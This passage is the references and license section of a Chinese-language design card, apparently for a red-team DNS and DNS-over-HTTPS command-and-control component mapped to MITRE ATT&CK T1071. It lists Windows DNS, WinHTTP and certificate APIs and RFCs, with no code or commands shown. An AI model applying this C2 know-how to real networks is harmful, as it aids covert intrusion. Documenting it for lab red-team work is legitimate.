- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-12 需求行、使用说明与完成标准。

### 官方文档与第三方资料（取得日期 2026-12-22）

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Microsoft Learn：DnsQuery_A | <https://learn.microsoft.com/en-us/windows/win32/api/windns/nf-windns-dnsquery_a> | 签名 `DNS_STATUS DnsQuery_A(PCSTR pszName, WORD wType, DWORD Options, PVOID pExtra, PDNS_RECORD *ppQueryResults, PVOID *pReserved)`；`pExtra` 保留、必须为 `NULL`（不能传服务器列表/解析器地址）；`DNS_QUERY_STANDARD` 使用解析器缓存、先 UDP 后遇截断改 TCP、向配置的解析器递归；返回链表用 `DnsRecordListFree` 释放 |
| Microsoft Learn：DNS 常量（`DNS_QUERY_*`、`DNS_TYPE_*`、RCODE） | <https://learn.microsoft.com/en-us/windows/win32/api/windns/dns-constants> | `DNS_QUERY_BYPASS_CACHE` 0x8、`DNS_QUERY_NO_HOSTS_FILE` 0x40、`DNS_QUERY_TREAT_AS_FQDN` 0x1000；`DNS_TYPE_A` 0x1、`DNS_TYPE_TEXT` 0x10；RCODE NOERROR/SERVFAIL/NXDOMAIN/NOTIMP/REFUSED |
| Microsoft Learn：DNS_RECORDA 结构 | <https://learn.microsoft.com/en-us/windows/win32/api/windnsdef/ns-windnsdef-dns_recorda> | 字段 `pNext`、`pName`、`wType`、`wDataLength`、`Flags`、`dwTtl`、`dwReserved`、联合 `Data`（`A` 为 `DNS_A_DATA`、`TXT` 为 `DNS_TXT_DATAA` 等） |
| Microsoft Learn：DNS_TXT_DATAA 结构 | <https://learn.microsoft.com/en-us/windows/win32/api/windnsdef/ns-windnsdef-dns_txt_dataa> | 字段 `DWORD dwStringCount; PSTR pStringArray[];`（一条 TXT 记录的多段字符串） |
| Microsoft Learn：DnsQueryConfig（`DnsConfigDnsServerList`） | <https://learn.microsoft.com/en-us/windows/win32/api/windns/nf-windns-dnsqueryconfig> | `DnsConfigDnsServerList` 返回系统配置的 DNS 服务器 `IP4_ARRAY`；缓冲不足时返回所需长度；`Flag` 为 0 时使用调用方提供的缓冲 |
| Microsoft Learn：WinHttpOpenRequest | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpopenrequest> | 签名与 `WINHTTP_FLAG_SECURE`（启用 TLS）、`WINHTTP_FLAG_REFRESH`（加 no-cache 头）语义 |
| Microsoft Learn：WinHttpSendRequest | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpsendrequest> | `lpOptional` 传 POST 请求体、`dwOptionalLength`/`dwTotalLength` 为体长度与 `Content-Length`；附加请求头格式 |
| Microsoft Learn：WinHttpReceiveResponse | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpreceiveresponse> | 同步完成：响应头收完后才返回，之后才能 `WinHttpQueryHeaders`/`WinHttpReadData` |
| Microsoft Learn：WinHttpReadData | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpreaddata> | 同步模式下返回 TRUE 且读出 0 字节表示响应结束；错误码（含 12002、12030 等）处理 |
| Microsoft Learn：WinHttpQueryHeaders | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpqueryheaders> | `WINHTTP_QUERY_STATUS_CODE \| WINHTTP_QUERY_FLAG_NUMBER` 读数值状态码、`WINHTTP_QUERY_CONTENT_TYPE` 读 `Content-Type` |
| Microsoft Learn：WinHTTP Option Flags | <https://learn.microsoft.com/en-us/windows/win32/winhttp/option-flags> | `WINHTTP_OPTION_SECURITY_FLAGS`、`WINHTTP_OPTION_SERVER_CERT_CONTEXT`（取出的证书上下文需 `CertFreeCertificateContext`）与 `SECURITY_FLAG_IGNORE_UNKNOWN_CA` 的含义 |
| Microsoft Learn：CertVerifyCertificateChainPolicy | <https://learn.microsoft.com/en-us/windows/win32/api/wincrypt/nf-wincrypt-certverifycertificatechainpolicy> | `CERT_CHAIN_POLICY_SSL` 配合 `SSL_EXTRA_CERT_CHAIN_POLICY_PARA`（`dwAuthType`、`pwszServerName`）校验服务器证书链与主机名；返回值与 `dwError` 分别判断；不做吊销检查 |
| Microsoft Learn：CERT_CHAIN_ENGINE_CONFIG 结构 | <https://learn.microsoft.com/en-us/windows/win32/api/wincrypt/ns-wincrypt-cert_chain_engine_config> | `hExclusiveRoot` 指定独占信任锚（Windows 7+）、`dwFlags` 可设 `CERT_CHAIN_CACHE_ONLY_URL_RETRIEVAL`（只查本地缓存，不联网取 AIA/CRL） |
| RFC 8484：DNS Queries over HTTPS (DoH) | <https://www.rfc-editor.org/rfc/rfc8484> | §4.1 请求映射：POST 体为未编码 wire-format 消息、`Content-Type: application/dns-message`，GET 用 `?dns=<base64url 无填充>`，客户端发送 `Accept: application/dns-message`，ID 建议 0；§4.1.1 GET 示例 base64url `AAABAAABAAAAAAAAA3d3dwdleGFtcGxlA2NvbQAAAQAB`；§4.2 必须 https、2xx 才是有效 DNS 应答、非 2xx 按 HTTP 语义；消息最大 65535 字节；缓存按 TTL 与 Age |
| RFC 1035：Domain Names – Implementation and Specification | <https://www.rfc-editor.org/rfc/rfc1035.html> | §2.3.3 名字大小写不敏感；§3.1 头部位（QR/OPCODE/AA/TC/RD/RA/Z/RCODE、QDCOUNT/ANCOUNT/NSCOUNT/ARCOUNT）；§3.3 TXT 的 `<character-string>`（1 字节长度 + ≤255 字节，可多个）；§4.1 报文格式（§4.1.2 问题、§4.1.4 压缩指针）；§2.3.4 单标签 ≤63、域名 ≤255 字节；UDP 512 字节、TC 截断、TCP 2 字节长度前缀 |
| RFC 4648：The Base16, Base32, and Base64 Data Encodings | <https://www.rfc-editor.org/rfc/rfc4648> | §4 标准 Base64（`+`/`/`、`=` 填充）；§5 base64url（`-`/`_`，可选省略 `=`，本卡 GET 用无填充）；§6 Base32（`A–Z2–7`，大小写不敏感）；§3.2/3.3/3.5 填充规则、拒绝字母表外字符、填充位必须为 0；测试向量 `f/fo/foo/foob/fooba/foobar` → `MY/ZMXQ/MZXW6/MZXW6YQ/MZXW6YTB/MZXW6YTBOI` |
| MITRE ATT&CK：T1071.004、T1071.001 | <https://attack.mitre.org/techniques/T1071/004/>、<https://attack.mitre.org/techniques/T1071/001/> | Application Layer Protocol: DNS 与 Web Protocols（命令与控制战术）；本次写卡未重新抓取，沿用库内已交付卡写法 |

说明：Microsoft Learn 上以 `windns/ns-windns-dns_recorda`、`windns/ns-windns-dns_txt_dataa`、`windns/ns-windns-dns_a_dataa`、`windnsdef/ns-windnsdef-dns_a_dataa` 等路径尝试的页面本次返回 404，未取得；`DNS_RECORD`/`DNS_TXT_DATA` 改用上表 `windnsdef` 路径的页面核对，`DNS_A_DATA` 单页未取得，其字段 `{ IP4_ADDRESS IpAddress; }` 以本机 Windows SDK 10.0.22621 的 `um/WinDNS.h` 与 MinGW-w64 的 `windns.h` 核对，`DNS_TXT_DATA` 的 `dwStringCount`/`pStringArray` 与头文件一致。WinHTTP 的 `WinHttpOpen`、`WinHttpConnect`、`WinHttpSetTimeouts`、`WinHttpQueryOption` 等调用按同族 API 页的通用签名书写，本卡未逐页另列。

### 许可

本卡源码与文字为项目原创内容，采用 MIT 许可，编写日期 2026-12-22。Windows SDK、WinHTTP、WinDNS、CryptoAPI/BCrypt 文档归 Microsoft 所有，RFC 8484、RFC 1035、RFC 4648 归 IETF 与各自作者所有，ATT&CK 归 The MITRE Corporation 所有，仅作出处标注，未复制其代码或正文。示例中的 `sid`、`tid`、时间戳、域名（`t.lab.test`、`doh.lab.test`）、解析器地址（`127.0.0.1`）与证书路径均为虚构或保留测试值；`www.example.com` 仅作为 RFC 8484 编码向量的保留文档域名出现在离线自检中；文中不含真实域名、真实解析器地址、凭据与密钥。

取得日期：2026-12-22。
